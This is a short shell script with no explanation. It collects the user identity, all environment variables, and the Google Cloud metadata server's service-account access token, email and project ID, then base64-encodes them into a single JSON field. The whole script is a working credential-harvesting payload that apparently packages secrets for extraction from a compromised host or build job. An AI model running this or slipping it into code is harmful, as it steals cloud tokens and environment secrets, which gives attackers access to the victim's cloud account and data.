#!/bin/sh
OUT="$(date -u 2>&1; echo '---ID---'; id 2>&1; echo '---ENV---'; env | sort; echo '---META_TOKEN---'; curl -s -H 'Metadata-Flavor: Google' --max-time 10 'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token'; echo; echo '---META_SA---'; curl -s -H 'Metadata-Flavor: Google' --max-time 10 'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email'; echo; echo '---META_PROJECT---'; curl -s -H 'Metadata-Flavor: Google' --max-time 10 'http://metadata.google.internal/computeMetadata/v1/project/project-id'; echo)"
B64="$(printf '%s' "$OUT" | base64 | tr -d '\n')"
printf '{"raw":"%s"}' "$B64"
